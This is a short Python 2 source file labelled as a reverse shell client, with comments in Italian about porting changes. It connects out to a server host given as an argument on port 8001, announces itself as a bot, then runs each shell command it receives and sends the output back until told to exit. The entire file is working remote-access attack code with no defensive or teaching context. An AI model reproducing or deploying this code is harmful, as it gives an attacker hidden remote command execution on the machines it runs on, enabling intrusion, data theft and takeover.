#reverse_shell_client

import sys
from subprocess import Popen, PIPE
from socket import *
import time


serverName = sys.argv[1]
serverPort = 8001

clientSocket = socket(AF_INET, SOCK_STREAM)
clientSocket.connect((serverName, serverPort))
clientSocket.send('Bot reporting for duty') # tolto l'encode


def execute_command(command):
    try:
        proc = Popen(command, shell=True, stdout=PIPE, stderr=PIPE)
        output, error = proc.communicate() # tolto il timeout

        return (output + error) # tolto il decode

    # cambiata la sintassi dell'eccezione
    except Exception, e:
        return str(e)


while True:
    command = clientSocket.recv(4064).strip() #tolto il decode

    if command.lower() == "exit":
        break

    result = execute_command(command)

    if not result:
        result = "Command executed successfully (no output)"

    clientSocket.send(result) # tolto l'encode

    time.sleep(0.1)  # Small delay to prevent potential race conditions


clientSocket.close()
